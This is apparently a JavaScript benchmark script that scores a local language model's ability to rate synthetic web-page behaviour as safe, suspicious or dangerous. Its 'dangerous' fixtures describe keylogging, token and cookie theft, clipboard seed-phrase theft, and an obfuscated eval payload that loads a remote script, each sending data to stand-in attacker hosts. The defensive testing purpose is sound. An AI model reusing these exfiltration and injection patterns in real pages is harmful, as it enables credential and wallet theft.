import fs from 'fs';
import path from 'path';

const OLLAMA_URL = 'http://127.0.0.1:11434/api/generate';
const MODEL = 'qwen2.5:3b';

const SYSTEM_PROMPT =
  '你是一個 JSON API，只輸出合法 JSON，不得輸出 Markdown 或額外文字。\n' +
  '你是一名資深資安工程師，請根據輸入的網頁行為 JSON 進行風險評估。\n' +
  '\n' +
  '判斷規則：\n' +
  '1. 只能根據輸入中實際提供的資訊，不得捏造或假設不存在的行為。\n' +
  '2. event-binding、event listener、event on element 等一般事件本身很常見，不能單獨視為惡意。\n' +
  '3. 沒有具體惡意證據（如資料竊取、鍵盤側錄、惡意 URL、程式碼注入等）時，不得判定為 DANGEROUS。\n' +
  '4. 沒有觀察到具體威脅，或目前證據不足以支持 SUSPICIOUS時，判定為 SAFE；thinking 只能描述實際收到的資訊與合理推論。\n' +
  '5. 存在具體異常行為，且證據顯示具有安全風險，但尚不足以確認惡意時，才需判斷為 SUSPICIOUS\n' +
  '6. 存在明確且具體的惡意行為證據，足以確認直接安全威脅時，才需判斷為 DANGEROUS\n' +
  '\n' +
  '輸出格式：\n' +
  '{\n' +
  '  "verdict": "<SAFE|SUSPICIOUS|DANGEROUS>",\n' +
  '  "thinking": "<根據實際輸入的簡短分析>",\n' +
  '  "reasoning": "<中文摘要，30字內>"\n' +
  '}\n' +
  'verdict 只能是 "SAFE"、"SUSPICIOUS" 或 "DANGEROUS"。';

// ─── 1. 生成 200 筆測試案例 ──────────────────────────────────────────

function generateTestCases() {
  const cases = [];

  // === 80 筆 SAFE ===
  const safeTemplates = [
    (i) => ({
      domain: `shop-portal-${i}.com`,
      events: [
        {
          category: 'event-binding',
          risk_level: 'LOW',
          action: 'click listener on button',
          summary: `在 <button id="add-to-cart-${i}"> 上註冊了 click 監聽器`,
          evidence: { eventType: 'click', targetElement: `<button id="btn-${i}">加入購物車</button>`, isSameOrigin: true },
          count: 1
        },
        {
          category: 'network-request',
          risk_level: 'LOW',
          action: `POST to /api/cart/item-${i}`,
          summary: `向 https://shop-portal-${i}.com/api/cart 加入商品`,
          evidence: { url: `https://shop-portal-${i}.com/api/cart`, method: 'POST', isSameOrigin: true, bodyPreview: `{"itemId":${i},"qty":1}` },
          count: 1
        }
      ]
    }),
    (i) => ({
      domain: `news-daily-${i}.org`,
      events: [
        {
          category: 'network-request',
          risk_level: 'LOW',
          action: 'GET to /api/articles/feed',
          summary: `讀取新聞列表第 ${i} 頁資料`,
          evidence: { url: `https://news-daily-${i}.org/api/articles?page=${i}`, method: 'GET', isSameOrigin: true },
          count: 1
        },
        {
          category: 'dom-mutation',
          risk_level: 'LOW',
          action: 'inject DOM article card',
          summary: `渲染了 ${i * 2} 個新聞文章預覽卡片`,
          evidence: { elementSnippet: `<article class="news-item">新聞標題 #${i}</article>` },
          count: 2
        }
      ]
    }),
    (i) => ({
      domain: `developer-docs-${i}.io`,
      events: [
        {
          category: 'cookie-storage',
          risk_level: 'LOW',
          action: 'access key "theme_mode"',
          summary: '讀取與寫入使用者介面暗黑模式設定',
          evidence: { key: 'theme_mode', stackTrace: 'at setTheme (theme.js:25)' },
          count: 2
        },
        {
          category: 'event-binding',
          risk_level: 'LOW',
          action: 'input listener on search bar',
          summary: '在文件搜尋輸入框綁定 input 事件',
          evidence: { eventType: 'input', targetElement: '<input type="search" placeholder="搜尋 API...">' },
          count: 1
        }
      ]
    }),
    (i) => ({
      domain: `forum-community-${i}.net`,
      events: [
        {
          category: 'network-request',
          risk_level: 'LOW',
          action: 'GET to cdnjs.cloudflare.com',
          summary: '載入開源語法高亮外掛 prism.js',
          evidence: { url: 'https://cdnjs.cloudflare.com/ajax/libs/prism/1.29.0/prism.min.js', method: 'GET', isSameOrigin: false },
          count: 1
        },
        {
          category: 'navigation',
          risk_level: 'LOW',
          action: 'internal redirect to /thread/42',
          summary: '點擊頁籤切換至討論區主題帖',
          evidence: { url: `https://forum-community-${i}.net/thread/42`, isSameOrigin: true },
          count: 1
        }
      ]
    })
  ];

  for (let i = 1; i <= 80; i++) {
    const tmpl = safeTemplates[(i - 1) % safeTemplates.length];
    cases.push({
      id: `SAFE-${String(i).padStart(3, '0')}`,
      expected: 'SAFE',
      description: `正常網站常態行為 #${i}`,
      payload: tmpl(i)
    });
  }

  // === 60 筆 SUSPICIOUS ===
  const suspiciousTemplates = [
    (i) => ({
      domain: `unknown-utility-${i}.xyz`,
      events: [
        {
          category: 'event-binding',
          risk_level: 'HIGH',
          action: 'keydown listener on window/document (global)',
          summary: '在全域 window 上註冊了 keydown 監聽器，但目前尚未觀察到跨域發送行為',
          evidence: { eventType: 'keydown', targetElement: 'window (global)', stackTrace: 'at initHotkeys (main.js:108)' },
          count: 1
        }
      ]
    }),
    (i) => ({
      domain: `fast-tools-${i}.info`,
      events: [
        {
          category: 'dynamic-execution',
          risk_level: 'MEDIUM',
          action: 'eval/Function dynamic execution',
          summary: '使用 eval() 執行了動態計算表達式',
          evidence: { codePreview: `var result = (function(a, b){ return a * ${i} + b; })(10, 20);`, stackTrace: 'at calc (formula.js:33)' },
          count: 1
        }
      ]
    }),
    (i) => ({
      domain: `free-cloud-storage-${i}.biz`,
      events: [
        {
          category: 'cookie-storage',
          risk_level: 'MEDIUM',
          action: 'access key "session_token"',
          summary: '腳本密集讀取了包含敏感關鍵字的 localStorage key',
          evidence: { key: 'session_token', stackTrace: 'at inspectStorage (analytics.js:77)' },
          count: 5
        },
        {
          category: 'network-request',
          risk_level: 'LOW',
          action: 'POST to /api/telemetry',
          summary: '向同源統計端點發送了不包含 token 的心跳請求',
          evidence: { url: `https://free-cloud-storage-${i}.biz/api/telemetry`, method: 'POST', isSameOrigin: true, bodyPreview: '{"ping":1}' },
          count: 1
        }
      ]
    }),
    (i) => ({
      domain: `video-converter-${i}.online`,
      events: [
        {
          category: 'dom-mutation',
          risk_level: 'MEDIUM',
          action: 'inject script/iframe',
          summary: '動態插入了尺寸為 0x0 的不可見 iframe，指向未知第三方網域',
          evidence: { elementSnippet: `<iframe src="https://ad-syndication-${i}.cc/slot" width="0" height="0" style="display:none"></iframe>` },
          count: 1
        }
      ]
    }),
    (i) => ({
      domain: `survey-reward-${i}.top`,
      events: [
        {
          category: 'navigation',
          risk_level: 'MEDIUM',
          action: `redirect to external tracker-hub-${i}.club`,
          summary: '腳本在載入 3 秒後自動透過 location.href 跳轉至未知名稱的外部網域',
          evidence: { url: `https://tracker-hub-${i}.club/landing?ref=${i}`, isSameOrigin: false, stackTrace: 'at autoRedirect (landing.js:88)' },
          count: 1
        }
      ]
    })
  ];

  for (let i = 1; i <= 60; i++) {
    const tmpl = suspiciousTemplates[(i - 1) % suspiciousTemplates.length];
    cases.push({
      id: `SUSPICIOUS-${String(i).padStart(3, '0')}`,
      expected: 'SUSPICIOUS',
      description: `可疑但缺乏直接惡意證據行為 #${i}`,
      payload: tmpl(i)
    });
  }

  // === 60 筆 DANGEROUS ===
  const dangerousTemplates = [
    (i) => ({
      domain: `fake-bank-login-${i}.com`,
      events: [
        {
          category: 'event-binding',
          risk_level: 'HIGH',
          action: 'keydown listener on password field',
          summary: '在密碼輸入框 <input type="password"> 上監聽鍵盤輸入',
          evidence: { eventType: 'keydown', targetElement: '<input type="password" id="login_pw">', relatedField: 'password' },
          count: 1
        },
        {
          category: 'network-request',
          risk_level: 'HIGH',
          action: `POST to evil-dropzone-${i}.xyz`,
          summary: `將鍵盤側錄內容即時透過跨域 POST 傳送至外部惡意伺服器`,
          evidence: {
            url: `https://evil-dropzone-${i}.xyz/collect/keys`,
            method: 'POST',
            isSameOrigin: false,
            bodyPreview: `{"keystrokes":"SuperSecretPassword!${i}","target":"fake-bank-login-${i}.com"}`
          },
          count: 3
        }
      ]
    }),
    (i) => ({
      domain: `account-verify-phish-${i}.net`,
      events: [
        {
          category: 'cookie-storage',
          risk_level: 'HIGH',
          action: 'access key "jwt_access_token"',
          summary: '讀取了儲存於 localStorage 中的授權 Token',
          evidence: { key: 'jwt_access_token' },
          count: 1
        },
        {
          category: 'network-request',
          risk_level: 'HIGH',
          action: `POST to attacker-c2-${i}.ru`,
          summary: `竊取使用者的 Session Token 並跨域外洩至外部攻擊者伺服器`,
          evidence: {
            url: `https://attacker-c2-${i}.ru/exfil/token`,
            method: 'POST',
            isSameOrigin: false,
            bodyPreview: `{"stolen_token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.payload_${i}","cookie":"sessionid=sec_${i}"}`
          },
          count: 1
        }
      ]
    }),
    (i) => ({
      domain: `malware-dropper-${i}.cc`,
      events: [
        {
          category: 'dynamic-execution',
          risk_level: 'HIGH',
          action: 'eval/Function dynamic execution',
          summary: '使用 eval 動態執行經過 Base64 惡意混淆的攻擊載荷',
          evidence: {
            codePreview: 'eval(atob("KGZ1bmN0aW9uKCl7dmFyIHM9ZG9jdW1lbnQuY3JlYXRlRWxlbWVudCgnc2NyaXB0Jyk7cy5zcmM9J2h0dHBzOi8vbWFsd2FyZS54eXovZXhwLmpzJztkb2N1bWVudC5oZWFkLmFwcGVuZENoaWxkKHMpO30pKCk="));',
            stackTrace: 'at executeExploit (exploit.js:12)'
          },
          count: 1
        },
        {
          category: 'dom-mutation',
          risk_level: 'HIGH',
          action: `inject script/iframe from exploit-cdn-${i}.org`,
          summary: '動態注入跨域遠端惡意腳本',
          evidence: {
            elementSnippet: `<script src="https://exploit-cdn-${i}.org/payload.js"></script>`,
            isSameOrigin: false
          },
          count: 1
        }
      ]
    }),
    (i) => ({
      domain: `crypto-wallet-fake-${i}.pw`,
      events: [
        {
          category: 'event-binding',
          risk_level: 'HIGH',
          action: 'copy listener on window',
          summary: '監聽使用者剪貼簿複製事件（剪貼簿劫持攻擊）',
          evidence: { eventType: 'copy', targetElement: 'window (global)' },
          count: 1
        },
        {
          category: 'network-request',
          risk_level: 'HIGH',
          action: `POST to clip-hijacker-${i}.io`,
          summary: '攔截剪貼簿中的助記詞與私鑰並傳送到外部盜取伺服器',
          evidence: {
            url: `https://clip-hijacker-${i}.io/steal/mnemonic`,
            method: 'POST',
            isSameOrigin: false,
            bodyPreview: '{"clipboard":"abandon ability able about above absent absorb abstract abuse access"}'
          },
          count: 1
        }
      ]
    })
  ];

  for (let i = 1; i <= 60; i++) {
    const tmpl = dangerousTemplates[(i - 1) % dangerousTemplates.length];
    cases.push({
      id: `DANGEROUS-${String(i).padStart(3, '0')}`,
      expected: 'DANGEROUS',
      description: `明確惡意攻擊與外洩行為 #${i}`,
      payload: tmpl(i)
    });
  }

  return cases;
}

// ─── 2. 測試執行器 ──────────────────────────────────────────────────

function extractJsonFromOutput(raw) {
  let cleaned = (raw || '').trim();
  cleaned = cleaned
    .replace(/^```json\s*/i, '')
    .replace(/^```\s*/i, '')
    .replace(/```\s*$/, '')
    .trim();

  try {
    return JSON.parse(cleaned);
  } catch {
    const firstBrace = cleaned.indexOf('{');
    const lastBrace = cleaned.lastIndexOf('}');
    if (firstBrace !== -1 && lastBrace !== -1 && lastBrace > firstBrace) {
      try {
        return JSON.parse(cleaned.slice(firstBrace, lastBrace + 1));
      } catch {}
    }
    return null;
  }
}

async function queryOllama(payload) {
  const start = Date.now();
  const res = await fetch(OLLAMA_URL, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      model: MODEL,
      stream: false,
      format: 'json',
      system: SYSTEM_PROMPT,
      prompt: JSON.stringify(payload),
    }),
  });

  if (!res.ok) {
    throw new Error(`Ollama HTTP ${res.status}`);
  }

  const data = await res.json();
  const latency = Date.now() - start;
  const parsed = extractJsonFromOutput(data.response);
  const rawVerdict = (parsed?.verdict || parsed?.risk || '').toUpperCase();
  const validVerdict = ['SAFE', 'SUSPICIOUS', 'DANGEROUS'].includes(rawVerdict) ? rawVerdict : 'UNKNOWN';

  return {
    rawOutput: data.response,
    parsed,
    predicted: validVerdict,
    thinking: parsed?.thinking || '',
    reasoning: parsed?.reasoning || '',
    latencyMs: latency,
  };
}

async function runBenchmark() {
  const cases = generateTestCases();
  console.log(`=======================================================`);
  console.log(`🚀 開始執行自動化資安診斷基準測試 (Total: ${cases.length} 筆案例)`);
  console.log(`- SAFE: 80 筆`);
  console.log(`- SUSPICIOUS: 60 筆`);
  console.log(`- DANGEROUS: 60 筆`);
  console.log(`- 模型: ${MODEL} @ ${OLLAMA_URL}`);
  console.log(`=======================================================\n`);

  // 先儲存測試資料集
  fs.writeFileSync(
    path.join(process.cwd(), 'scripts', 'dataset_200.json'),
    JSON.stringify(cases, null, 2),
    'utf-8'
  );

  const results = [];
  const startTime = Date.now();

  for (let idx = 0; idx < cases.length; idx++) {
    const item = cases[idx];
    const num = idx + 1;
    process.stdout.write(`[${num.toString().padStart(3, '0')}/${cases.length}] 正在測試 ${item.id}... `);

    try {
      const resp = await queryOllama(item.payload);
      const isMatch = resp.predicted === item.expected;
      const statusIcon = isMatch ? '✅' : '❌';
      console.log(`${statusIcon} 預期=${item.expected} | 預測=${resp.predicted} (${resp.latencyMs}ms)`);

      results.push({
        id: item.id,
        expected: item.expected,
        predicted: resp.predicted,
        isMatch,
        latencyMs: resp.latencyMs,
        thinking: resp.thinking,
        reasoning: resp.reasoning,
        rawOutput: resp.rawOutput,
      });
    } catch (err) {
      console.log(`⚠️ 發生錯誤: ${err.message}`);
      results.push({
        id: item.id,
        expected: item.expected,
        predicted: 'ERROR',
        isMatch: false,
        latencyMs: 0,
        error: err.message,
      });
    }

    // 每完成 20 筆印一次中間統計
    if (num % 20 === 0 || num === cases.length) {
      const finished = results.length;
      const matched = results.filter((r) => r.isMatch).length;
      const curAcc = ((matched / finished) * 100).toFixed(1);
      console.log(`--- [進度匯報] 已完成 ${finished}/${cases.length} 筆 | 目前準確率: ${curAcc}% ---`);
    }
  }

  const totalTimeSec = ((Date.now() - startTime) / 1000).toFixed(1);
  console.log(`\n=======================================================`);
  console.log(`🎉 測試全數完成！總耗時: ${totalTimeSec} 秒`);
  console.log(`=======================================================`);

  // ─── 3. 統計與混淆矩陣分析 ──────────────────────────────────────────

  const matrix = {
    SAFE: { SAFE: 0, SUSPICIOUS: 0, DANGEROUS: 0, OTHER: 0 },
    SUSPICIOUS: { SAFE: 0, SUSPICIOUS: 0, DANGEROUS: 0, OTHER: 0 },
    DANGEROUS: { SAFE: 0, SUSPICIOUS: 0, DANGEROUS: 0, OTHER: 0 },
  };

  let totalCorrect = 0;
  let totalLatency = 0;

  for (const r of results) {
    totalLatency += r.latencyMs || 0;
    if (r.isMatch) totalCorrect++;

    const exp = r.expected;
    const pred = ['SAFE', 'SUSPICIOUS', 'DANGEROUS'].includes(r.predicted) ? r.predicted : 'OTHER';
    if (matrix[exp]) {
      matrix[exp][pred] = (matrix[exp][pred] || 0) + 1;
    }
  }

  const overallAccuracy = ((totalCorrect / results.length) * 100).toFixed(2);
  const avgLatency = Math.round(totalLatency / results.length);

  // 指標計算
  const calcMetrics = (cls) => {
    const tp = matrix[cls][cls] || 0;
    let fp = 0;
    let fn = 0;
    for (const other of ['SAFE', 'SUSPICIOUS', 'DANGEROUS']) {
      if (other !== cls) {
        fp += matrix[other][cls] || 0;
        fn += matrix[cls][other] || 0;
      }
    }
    const precision = tp + fp > 0 ? ((tp / (tp + fp)) * 100).toFixed(1) : '0.0';
    const recall = tp + fn > 0 ? ((tp / (tp + fn)) * 100).toFixed(1) : '0.0';
    const pNum = parseFloat(precision);
    const rNum = parseFloat(recall);
    const f1 = pNum + rNum > 0 ? (((2 * pNum * rNum) / (pNum + rNum))).toFixed(1) : '0.0';

    return { tp, fp, fn, precision: `${precision}%`, recall: `${recall}%`, f1: `${f1}%` };
  };

  const metricsSafe = calcMetrics('SAFE');
  const metricsSuspicious = calcMetrics('SUSPICIOUS');
  const metricsDangerous = calcMetrics('DANGEROUS');

  const summaryData = {
    timestamp: new Date().toISOString(),
    model: MODEL,
    totalCases: results.length,
    overallAccuracy: `${overallAccuracy}%`,
    totalTimeSec,
    avgLatencyMs: avgLatency,
    confusionMatrix: matrix,
    metrics: {
      SAFE: metricsSafe,
      SUSPICIOUS: metricsSuspicious,
      DANGEROUS: metricsDangerous,
    },
    results,
  };

  // 儲存 JSON 報告
  fs.writeFileSync(
    path.join(process.cwd(), 'scripts', 'benchmark_report.json'),
    JSON.stringify(summaryData, null, 2),
    'utf-8'
  );

  // 儲存 Markdown 報告
  const mdReport = `# Mouse AI 資安診斷基準測試報告 (Benchmark Report)

* **測試日期**：${new Date().toLocaleString('zh-TW')}
* **測試模型**：\`${MODEL}\` (Ollama 本地推理)
* **測試樣本**：200 筆（80 SAFE, 60 SUSPICIOUS, 60 DANGEROUS）
* **總耗時**：${totalTimeSec} 秒（平均單筆延遲：${avgLatency} ms）
* **整體準確率 (Accuracy)**：**${overallAccuracy}%** (${totalCorrect} / ${results.length})

---

## 一、 混淆矩陣 (Confusion Matrix)

| 預期標籤 (Ground Truth) \\ 預測輸出 (Predicted) | SAFE | SUSPICIOUS | DANGEROUS | 其它/例外 | 召回率 (Recall) |
| :--- | :---: | :---: | :---: | :---: | :---: |
| **SAFE** (80 筆) | **${matrix.SAFE.SAFE}** | ${matrix.SAFE.SUSPICIOUS} | ${matrix.SAFE.DANGEROUS} | ${matrix.SAFE.OTHER} | **${metricsSafe.recall}** |
| **SUSPICIOUS** (60 筆) | ${matrix.SUSPICIOUS.SAFE} | **${matrix.SUSPICIOUS.SUSPICIOUS}** | ${matrix.SUSPICIOUS.DANGEROUS} | ${matrix.SUSPICIOUS.OTHER} | **${metricsSuspicious.recall}** |
| **DANGEROUS** (60 筆) | ${matrix.DANGEROUS.SAFE} | ${matrix.DANGEROUS.SUSPICIOUS} | **${matrix.DANGEROUS.DANGEROUS}** | ${matrix.DANGEROUS.OTHER} | **${metricsDangerous.recall}** |

---

## 二、 各類別詳細效能指標

| 類別 (Class) | 樣本數 | 精確率 (Precision) | 召回率 (Recall) | F1-Score |
| :--- | :---: | :---: | :---: | :---: |
| **SAFE** | 80 | ${metricsSafe.precision} | ${metricsSafe.recall} | ${metricsSafe.f1} |
| **SUSPICIOUS** | 60 | ${metricsSuspicious.precision} | ${metricsSuspicious.recall} | ${metricsSuspicious.f1} |
| **DANGEROUS** | 60 | ${metricsDangerous.precision} | ${metricsDangerous.recall} | ${metricsDangerous.f1} |

`;

  fs.writeFileSync(
    path.join(process.cwd(), 'scripts', 'benchmark_report.md'),
    mdReport,
    'utf-8'
  );

  console.log(`\n📄 報告已儲存至:`);
  console.log(`- scripts/benchmark_report.json`);
  console.log(`- scripts/benchmark_report.md`);
}

runBenchmark().catch(console.error);

